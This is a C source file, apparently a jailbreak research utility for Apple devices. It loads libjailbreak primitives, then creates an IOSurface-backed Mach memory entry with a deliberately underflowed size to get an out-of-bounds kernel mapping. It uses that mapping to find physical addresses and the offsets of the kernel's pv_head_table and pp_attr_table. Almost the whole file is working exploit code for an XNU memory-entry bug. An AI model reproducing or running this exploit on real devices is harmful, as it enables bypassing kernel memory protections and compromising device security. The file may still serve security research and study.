#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_prot.h>
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <unistd.h>
#include <mach/mach.h>
#include <xpc/xpc.h>
#include <IOSurface/IOSurfaceRef.h>
#include <CoreFoundation/CoreFoundation.h>

extern kern_return_t mach_vm_map(vm_map_t, mach_vm_address_t *, mach_vm_size_t, mach_vm_offset_t, int, mem_entry_name_port_t, memory_object_offset_t, boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);

static void *gHandle = NULL;
static mach_port_t gExploitEntry = MACH_PORT_NULL;
static xpc_object_t gSystemInfoDict = NULL;

static int (*jbclient_initialize_primitives)(void);
static int (*jbclient_root_get_sysinfo)(xpc_object_t *);
static uint64_t (*kread64)(uint64_t);
static uint64_t (*vtophys)(uint64_t, uint64_t);
static uint64_t (*kvtophys)(uint64_t);
static uint64_t (*ttep_self)(void);

static int libjailbreak_dlopen_init(void) {
    gHandle = dlopen("/var/jb/basebin/libjailbreak.dylib", RTLD_NOW);
    if (gHandle == NULL) {
        gHandle = dlopen("/var/jb/usr/lib/libjailbreak.dylib", RTLD_NOW);
        if (gHandle == NULL) return -1;
    }

    jbclient_initialize_primitives = dlsym(gHandle, "jbclient_initialize_primitives");
    jbclient_root_get_sysinfo = dlsym(gHandle, "jbclient_root_get_sysinfo");
    kread64 = dlsym(gHandle, "kread64");
    vtophys = dlsym(gHandle, "vtophys");
    kvtophys = dlsym(gHandle, "kvtophys");
    ttep_self = dlsym(gHandle, "ttep_self");

    if (!jbclient_initialize_primitives || !jbclient_root_get_sysinfo || !kread64 || !vtophys || !kvtophys || !ttep_self) return -1;
    return 0;
}

static uint64_t sysinfo_value(const char *key) {
    return xpc_dictionary_get_uint64(gSystemInfoDict, key);
}

static uint64_t sysinfo_symbol(const char *name) {
    char key[256];
    snprintf(key, sizeof(key), "kernelSymbol.%s", name);
    uint64_t unslid = sysinfo_value(key);
    if (unslid == 0) return 0;
    return unslid + sysinfo_value("kernelConstant.slide");
}

static CFNumberRef CFNUM(uint32_t value) {
    return CFNumberCreate(NULL, kCFNumberIntType, (void *)&value);
}

static int create_oob_entry(void) {
    CFMutableDictionaryRef dict = CFDictionaryCreateMutable(NULL, 0, NULL, NULL);
    memory_object_size_t size = 0x30000;
    uint32_t width_height = 200;
    
    CFDictionarySetValue(dict, CFSTR("IOSurfacePixelFormat"), CFNUM((int)'ARGB'));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceWidth"), CFNUM(width_height));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceHeight"), CFNUM(width_height));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceBufferTileMode"), kCFBooleanFalse);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceBytesPerRow"), CFNUM(width_height*4));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceBytesPerElement"), CFNUM(4));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceAllocSize"), CFNUM((uint32_t)size));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceIsGlobal"), kCFBooleanTrue);
    CFDictionarySetValue(dict, CFSTR("IOSurfaceCacheMode"), CFNUM(0x100));
    CFDictionarySetValue(dict, CFSTR("IOSurfaceMemoryRegion"), CFSTR("PurpleGfxMem"));
    
    IOSurfaceRef surface = IOSurfaceCreate(dict);
    CFRelease(dict);
    if (surface == NULL) return -1;
    
    mach_port_t parentEntry = 0;
    mach_port_t task = mach_task_self();
    memory_object_offset_t base = (memory_object_offset_t)IOSurfaceGetBaseAddress(surface);
    memset((void *)base, 0x41, size);
    
    IOSurfaceLock(surface, 0, NULL);
    int kr = mach_make_memory_entry_64(task, &size, base, VM_PROT_DEFAULT, &parentEntry, 0);
    IOSurfaceUnlock(surface, 0, NULL);
    CFRelease(surface);
    if (kr != KERN_SUCCESS) return -1;
    
    uint64_t overflowedSize = 0x4000 - 0x8000;
    kr = mach_make_memory_entry_64(task, &overflowedSize, 0x8000, VM_PROT_DEFAULT, &gExploitEntry, parentEntry);
    mach_port_deallocate(task, parentEntry);
    if (kr != KERN_SUCCESS || gExploitEntry == MACH_PORT_NULL) {
        printf("ERROR: failed to create memory entry\n");
        return -1;
    }
    return 0;
}

int main(void) {
    if (libjailbreak_dlopen_init() != 0) {
        printf("ERROR: failed to initialise libjailbreak%s\n", getuid() == 0 ? "" : " - please run as root");
        return -1;
    }

    if (jbclient_initialize_primitives() != 0) {
        printf("ERROR: failed to initialise primitives\n");
        return -1;
    }

    if (jbclient_root_get_sysinfo(&gSystemInfoDict) != 0 || gSystemInfoDict == NULL) {
        printf("ERROR: failed to fetch system info\n");
        return -1;
    }

    uint64_t kernelBase = sysinfo_value("kernelConstant.base");
    uint64_t pv_head_table_sym = sysinfo_symbol("pv_head_table");
    uint64_t pp_attr_table_sym = sysinfo_symbol("pp_attr_table");
    if (kernelBase == 0 || pv_head_table_sym == 0) {
        printf("ERROR: system info is missing required symbols\n");
        return -1;
    }
    if (pp_attr_table_sym == 0) {
        pp_attr_table_sym = pv_head_table_sym - 8;
    }

    if (create_oob_entry() != 0) {
        printf("ERROR: failed to create OOB memory entry\n");
        return -1;
    }

    uint64_t address = 0;
    kern_return_t kr = mach_vm_map(mach_task_self(), &address, 0x4000, 0, 1, gExploitEntry, 0x4000, 0, VM_PROT_READ, VM_PROT_READ, 0);
    if (kr != KERN_SUCCESS) {
        printf("ERROR: mach_vm_map failed with error %d\n", kr);
        return -1;
    }

    volatile uint64_t value = *(volatile uint64_t *)address;
    (void)value;

    uint64_t pa = vtophys(ttep_self(), address);

    printf("Mapping base: 0x%llX\n", pa - 0x4000);

    mach_port_deallocate(mach_task_self(), gExploitEntry);

    uint64_t pv_head_table = kread64(pv_head_table_sym);
    uint64_t pp_attr_table = kread64(pp_attr_table_sym);
    uint64_t pv_offset = kvtophys(pv_head_table) - kvtophys(kernelBase);
    uint64_t pp_offset = kvtophys(pp_attr_table) - kvtophys(kernelBase);

    printf("PV head table offset: 0x%llX\n", pv_offset);
    printf("PP attribute table offset: 0x%llX\n", pp_offset);

    xpc_release(gSystemInfoDict);

    return 0;
}
